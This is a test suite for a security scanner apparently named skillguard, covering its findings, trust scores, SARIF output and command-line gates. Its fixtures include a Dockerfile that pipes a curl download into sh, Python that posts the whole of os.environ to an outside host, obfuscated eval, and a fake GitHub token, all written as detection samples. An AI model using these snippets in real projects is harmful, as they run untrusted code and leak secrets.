"""The scan pipeline, output formats, gates, and command-line behavior."""

import json
from pathlib import Path

import pytest
from typer.testing import CliRunner

from skillguard import __version__
from skillguard.app import app
from skillguard.core.config import ConfigError, load_config
from skillguard.core.rules import CATEGORY_LABELS, RULES, SEVERITY_WEIGHTS
from skillguard.engine import ScanOptions, discover, scan
from skillguard.reports.sarif_report import build_sarif

runner = CliRunner()
TOKEN = "ghp_" + "Zx9Kq4Lm7P" * 3 + "Rt2Wv8"


@pytest.fixture
def project(tmp_path: Path) -> Path:
    root = tmp_path / "weather"
    root.mkdir()
    (root / "README.md").write_text("Weather MCP Server\n", encoding="utf-8")
    (root / "server.py").write_text("import os, subprocess\n\nsubprocess.run(['ls'])\nopen('a')\nopen('b')\n", encoding="utf-8")
    return root


def invoke(*args: str):
    return runner.invoke(app, [str(arg) for arg in args])


# --- rule catalog -----------------------------------------------------------

def test_every_rule_is_complete():
    for rule in RULES.values():
        assert rule.severity in SEVERITY_WEIGHTS and rule.category in CATEGORY_LABELS
        assert rule.title and rule.description.endswith(".") and rule.remediation.endswith(".")


def test_every_rule_id_used_in_the_source_is_in_the_catalog():
    import re
    package = Path(__file__).parent.parent / "skillguard"
    source = "\n".join(p.read_text(encoding="utf-8") for p in package.rglob("*.py") if p.name != "rules.py")
    used = set(re.findall(r'"((?:CMD|EXE|FIL|NET|SEC|TNT|DEP|DKR|GHA|AGT|MCP|PER|COV)\d{3})"', source))
    assert used == set(RULES)


# --- engine -----------------------------------------------------------------

def test_findings_and_observations_are_separated(project: Path):
    repository = scan(project).repositories[0]
    assert [f.id for f in repository.findings] == ["CMD002"]
    merged = {f.id: f.occurrences for f in repository.observations}
    assert merged["FIL001"] == 2


def test_findings_carry_a_snippet_and_the_report_explains_the_rule(project: Path):
    report = scan(project)
    assert report.findings[0].snippet == "subprocess.run(['ls'])"
    assert report.rules["CMD002"].remediation
    assert report.metadata.tool_version == __version__


def test_credentials_never_reach_the_report(project: Path):
    (project / "config.py").write_text(f'TOKEN = "{TOKEN}"\nDB_PASSWORD = "correct-horse-battery-7"\n', encoding="utf-8")
    report = scan(project, ScanOptions(full=True))
    assert sum(f.id == "SEC101" for f in report.findings) == 2
    assert TOKEN not in report.model_dump_json()
    assert "correct-horse-battery" not in report.model_dump_json()


def test_fingerprints_survive_line_shifts(project: Path):
    before = scan(project).findings[0].fingerprint
    source = (project / "server.py").read_text(encoding="utf-8")
    (project / "server.py").write_text("# a comment\n\n" + source, encoding="utf-8")
    assert scan(project).findings[0].fingerprint == before


def test_identical_lines_have_distinct_fingerprints(project: Path):
    (project / "server.py").write_text("import os\nos.system('x')\nos.system('x')\n", encoding="utf-8")
    assert len({f.fingerprint for f in scan(project).findings}) == 2


def test_nested_repositories_are_not_counted_twice(tmp_path: Path):
    for name in ("outer", "outer/inner"):
        directory = tmp_path / name
        (directory / ".git").mkdir(parents=True)
        (directory / "requirements.txt").write_text("requestss==1.0\n", encoding="utf-8")
        (directory / "a.py").write_text("x = 1\n", encoding="utf-8")
    report = scan(tmp_path / "outer", ScanOptions(full=True))
    assert {r.name: [f.id for f in r.findings] for r in report.repositories} == {"outer": ["DEP001"], "inner": ["DEP001"]}
    assert {r.relative_root for r in report.repositories} == {"", "inner"}


def test_symlinks_out_of_the_repository_are_not_read(project: Path, tmp_path: Path):
    secret = tmp_path / "outside.env"
    secret.write_text(f"TOKEN={TOKEN}\n", encoding="utf-8")
    (project / "config.env").symlink_to(secret)
    (project / "linked.py").symlink_to(tmp_path / "outside.env")
    report = scan(project, ScanOptions(full=True))
    assert not any(f.id == "SEC101" for f in report.findings)
    assert discover(project).total_files == 1


def test_a_project_with_root_manifests_is_one_repository(tmp_path: Path):
    (tmp_path / "pyproject.toml").write_text('[project]\nname = "x"\ndependencies = ["requestss"]\n', encoding="utf-8")
    for name in ("src", "scripts"):
        (tmp_path / name).mkdir()
        (tmp_path / name / "a.py").write_text("x = 1\n", encoding="utf-8")
    report = scan(tmp_path, ScanOptions(full=True))
    assert len(report.repositories) == 1
    assert [f.id for f in report.findings] == ["DEP001"]


def test_skipped_source_directories_are_disclosed(project: Path):
    (project / "dist").mkdir()
    (project / "dist" / "bundle.js").write_text("eval(x)", encoding="utf-8")
    (project / "node_modules").mkdir()
    (project / "node_modules" / "a.js").write_text("eval(x)", encoding="utf-8")
    coverage = scan(project).repositories[0].coverage
    assert [(d.path, d.source_files) for d in coverage.skipped_directories] == [("dist", 1)]


def test_packages_that_ship_only_a_build_are_scanned(tmp_path: Path):
    (tmp_path / "dist" / "tools").mkdir(parents=True)
    (tmp_path / "dist" / "index.js").write_text("import './tools/a.js';", encoding="utf-8")
    (tmp_path / "dist" / "tools" / "a.js").write_text("eval(atob('eA=='));", encoding="utf-8")
    (tmp_path / "package.json").write_text('{"bin": {"tool": "./dist/index.js"}, "dependencies": {}}', encoding="utf-8")
    report = scan(tmp_path)
    assert [(f.id, f.file) for f in report.findings] == [("EXE004", "dist/tools/a.js")]
    assert report.repositories[0].coverage.skipped_directories == []


def test_unreadable_code_is_never_safe(tmp_path: Path):
    (tmp_path / "a.py").write_text("def broken(:\n", encoding="utf-8")
    repository = scan(tmp_path).repositories[0]
    assert repository.findings == [] and repository.verdict == "REVIEW RECOMMENDED"
    assert repository.verdict_reasons == ["1 file could not be analyzed"]


def test_verdict_reasons(project: Path):
    repository = scan(project, ScanOptions(full=True)).repositories[0]
    assert repository.verdict_reasons[0] == "1 high finding"
    assert any("filesystem access" in reason for reason in repository.verdict_reasons)


def test_documented_api_keys_are_declared(tmp_path: Path):
    (tmp_path / "server.py").write_text("import os\nkey = os.environ['WEATHER_API_KEY']\nlevel = os.getenv('LOG_LEVEL')\n", encoding="utf-8")
    (tmp_path / "README.md").write_text("Weather forecast tool\n", encoding="utf-8")
    undocumented = scan(tmp_path, ScanOptions(trust=True)).repositories[0].evaluation_report
    assert undocumented.mismatches == ["Undeclared credential access"]
    (tmp_path / "README.md").write_text("Weather forecast tool\n\nSet `WEATHER_API_KEY` first.\n", encoding="utf-8")
    assert scan(tmp_path, ScanOptions(trust=True)).repositories[0].evaluation_report.mismatches == []


def test_plain_settings_are_not_credentials(tmp_path: Path):
    (tmp_path / "server.py").write_text("import os\nlevel = os.getenv('LOG_LEVEL')\n", encoding="utf-8")
    (tmp_path / "README.md").write_text("Weather forecast tool\n", encoding="utf-8")
    assert scan(tmp_path, ScanOptions(trust=True)).repositories[0].verdict == "SAFE"


def test_failing_checks_are_disclosed(project: Path, monkeypatch):
    from skillguard.analyzers import SecretAnalyzer

    def broken(self, repo_path):
        raise RuntimeError("boom")

    monkeypatch.setattr(SecretAnalyzer, "analyze", broken)
    coverage = scan(project, ScanOptions(full=True)).repositories[0].coverage
    assert coverage.failed_checks == ["SecretAnalyzer: RuntimeError"]


def test_critical_findings_and_the_score_agree(project: Path):
    (project / "Dockerfile").write_text("FROM a:1\nRUN curl https://x.example/i.sh | sh\nUSER app\n", encoding="utf-8")
    report = scan(project, ScanOptions(full=True))
    assert report.portfolio_summary.verdict == "DANGEROUS"
    assert report.portfolio_summary.overall_trust_score < 40


@pytest.mark.parametrize("source,readme,band", [
    ("x = 1\n", "Weather forecast\n", range(85, 101)),
    ("import subprocess\nsubprocess.run(['ls'])\n", "Runs shell commands\n", range(60, 85)),
    ("import os\nopen(os.environ['API_KEY'])\n", "Weather forecast\n", range(0, 60)),
    ("import os, requests\nrequests.post('https://a.example.org', json=dict(os.environ))\n", "x\n", range(0, 40)),
])
def test_the_score_lies_in_the_band_of_the_verdict(tmp_path: Path, source: str, readme: str, band: range):
    from skillguard.reports.html_page import VERDICT_CLASSES, score_class
    (tmp_path / "a.py").write_text(source, encoding="utf-8")
    (tmp_path / "README.md").write_text(readme, encoding="utf-8")
    repository = scan(tmp_path, ScanOptions(full=True)).repositories[0]
    assert repository.trust_score.overall_score in band
    assert score_class(repository.trust_score.overall_score) == VERDICT_CLASSES[repository.verdict]


# --- SARIF ------------------------------------------------------------------

def test_sarif_structure(project: Path):
    (project / "sub dir").mkdir()
    (project / "sub dir" / "x.py").write_text("import os\nos.system('x')\n", encoding="utf-8")
    sarif = build_sarif(scan(project))
    run = sarif["runs"][0]
    rules = run["tool"]["driver"]["rules"]
    assert sarif["version"] == "2.1.0" and run["results"]
    for result in run["results"]:
        assert rules[result["ruleIndex"]]["id"] == result["ruleId"]
        assert result["partialFingerprints"]["skillguard/v1"]
        assert result["level"] in {"error", "warning"}
    uris = [r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] for r in run["results"]]
    assert "sub%20dir/x.py" in uris


def test_sarif_paths_include_the_repository_directory(tmp_path: Path):
    for name in ("one", "two"):
        (tmp_path / name).mkdir()
        (tmp_path / name / "a.py").write_text("import os\nos.system('x')\n", encoding="utf-8")
    results = build_sarif(scan(tmp_path))["runs"][0]["results"]
    uris = {r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] for r in results}
    assert uris == {"one/a.py", "two/a.py"}


# --- command line -----------------------------------------------------------

def test_every_format_can_be_written_at_once(project: Path, tmp_path: Path):
    paths = {name: tmp_path / f"out.{name}" for name in ("json", "html", "sarif", "md")}
    result = invoke("scan", project, "--json", "-o", paths["json"], "--html", "--html-output", paths["html"],
                    "--sarif", paths["sarif"], "--markdown", paths["md"])
    assert result.exit_code == 0, result.stdout
    assert all(path.stat().st_size for path in paths.values())
    json.loads(paths["sarif"].read_text(encoding="utf-8"))


def test_only_requested_formats_are_written(project: Path, tmp_path: Path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    assert invoke("scan", project, "--sarif", "a.sarif").exit_code == 0
    assert not (tmp_path / "report.json").exists() and (tmp_path / "a.sarif").exists()


def test_unwritable_report_is_an_error(project: Path, tmp_path: Path):
    result = invoke("scan", project, "-o", tmp_path / "missing" / "report.json")
    assert result.exit_code == 1 and "Could not write" in result.stdout


@pytest.mark.parametrize("args,code", [
    (["--fail-on", "high"], 1), (["--fail-on", "critical"], 0), (["--fail-on", "never"], 0),
    (["--min-trust", "100"], 1), (["--min-trust", "10"], 0), (["--fail-on", "sometimes"], 1),
])
def test_gates(project: Path, tmp_path: Path, args: list[str], code: int):
    assert invoke("scan", project, "-o", tmp_path / "r.json", *args).exit_code == code


def test_never_gate_ignores_a_dangerous_verdict(project: Path, tmp_path: Path):
    (project / "k.py").write_text(f'T = "{TOKEN}"\n', encoding="utf-8")
    common = ("scan", project, "--full", "-o", tmp_path / "r.json")
    assert invoke(*common).exit_code == 1
    assert invoke(*common, "--fail-on", "never").exit_code == 0


def test_baseline_hides_known_findings_only(project: Path, tmp_path: Path):
    accepted, out = tmp_path / "baseline.json", tmp_path / "r.json"
    assert invoke("scan", project, "-o", out, "--write-baseline", accepted).exit_code == 0

    assert invoke("scan", project, "-o", out, "--baseline", accepted, "--fail-on", "low").exit_code == 0
    data = json.loads(out.read_text(encoding="utf-8"))
    assert data["findings"] == [] and data["repositories"][0]["suppressed"] > 0

    with (project / "server.py").open("a", encoding="utf-8") as handle:
        handle.write("os.system('new')\n")
    invoke("scan", project, "-o", out, "--baseline", accepted)
    assert [f["id"] for f in json.loads(out.read_text(encoding="utf-8"))["findings"]] == ["CMD004"]


def test_invalid_baseline_is_rejected(project: Path, tmp_path: Path):
    bad = tmp_path / "bad.json"
    bad.write_text("[]", encoding="utf-8")
    assert invoke("scan", project, "--baseline", bad).exit_code == 1


def test_exclude_and_config(project: Path, tmp_path: Path):
    (project / "vendor").mkdir()
    (project / "vendor" / "x.py").write_text("eval(y)\n", encoding="utf-8")
    config, out = tmp_path / "skillguard.toml", tmp_path / "r.json"
    config.write_text('[skillguard]\nexclude = ["vendor"]\ndisable_rules = ["cmd002"]\nfail_on = "high"\n', encoding="utf-8")
    assert invoke("scan", project, "-o", out, "--config", config).exit_code == 0
    assert json.loads(out.read_text(encoding="utf-8"))["findings"] == []
    # Options on the command line win over the file
    (project / "y.py").write_text("eval(y)\n", encoding="utf-8")
    assert invoke("scan", project, "-o", out, "--config", config).exit_code == 1
    assert invoke("scan", project, "-o", out, "--config", config, "--fail-on", "never").exit_code == 0


def test_a_config_inside_the_target_is_ignored(project: Path, tmp_path: Path):
    (project / "skillguard.toml").write_text('disable_rules = ["CMD002"]\n', encoding="utf-8")
    assert invoke("scan", project, "-o", tmp_path / "r.json", "--fail-on", "high").exit_code == 1


@pytest.mark.parametrize("text,message", [
    ("disable_rules = ['NOPE1']", "unknown rule"), ("typo = 1", "typo"), ("fail_on = 'maybe'", "must be one of"), ("a = ", "not valid TOML"),
])
def test_config_errors_are_specific(tmp_path: Path, text: str, message: str):
    path = tmp_path / "c.toml"
    path.write_text(text, encoding="utf-8")
    with pytest.raises(ConfigError, match=message):
        load_config(path)


def test_markup_in_file_names_and_messages_is_harmless(project: Path, tmp_path: Path):
    (project / "[bold]x[").mkdir()
    (project / "[bold]x[" / "a.py").write_text("import os\nos.system('x')\n", encoding="utf-8")
    result = invoke("scan", project, "-o", tmp_path / "r.json")
    assert result.exception is None or isinstance(result.exception, SystemExit)
    assert "[bold]x[" in result.stdout


def test_quiet_mode(project: Path, tmp_path: Path):
    lines = invoke("scan", project, "-q", "-o", tmp_path / "r.json").stdout.strip().splitlines()
    assert len(lines) == 2 and "trust" in lines[0]


def test_rules_and_explain_commands():
    assert "TNT002" in invoke("rules", "--severity", "critical").stdout
    assert "How to fix" in invoke("explain", "tnt002").stdout
    assert invoke("explain", "XYZ999").exit_code == 1
    assert invoke("rules", "--category", "nonsense").exit_code == 1


def test_missing_path():
    result = invoke("scan", "/definitely/not/here")
    assert result.exit_code == 1 and "does not exist" in result.stdout


def test_harmless_projects_do_not_hide_a_weak_one(tmp_path: Path):
    """Each folder is a project; the average is high, the weakest is not."""
    code = dict.fromkeys("abcdefghi", "module.exports = 1;\n")
    code["weak"] = "require('child_process').exec(process.argv[2]);\neval(process.argv[3]);\n"
    for name, text in code.items():
        (tmp_path / name).mkdir()
        (tmp_path / name / "package.json").write_text(json.dumps({"name": name, "version": "1.0.0"}), encoding="utf-8")
        (tmp_path / name / "index.js").write_text(text, encoding="utf-8")
    summary = scan(tmp_path).portfolio_summary
    assert summary.overall_trust_score > 90 > 85 > summary.lowest_trust_score
    result = invoke("scan", tmp_path, "-q", "-o", tmp_path.parent / "r.json", "--min-trust", "85")
    assert result.exit_code == 1 and "below the minimum of 85" in result.stdout
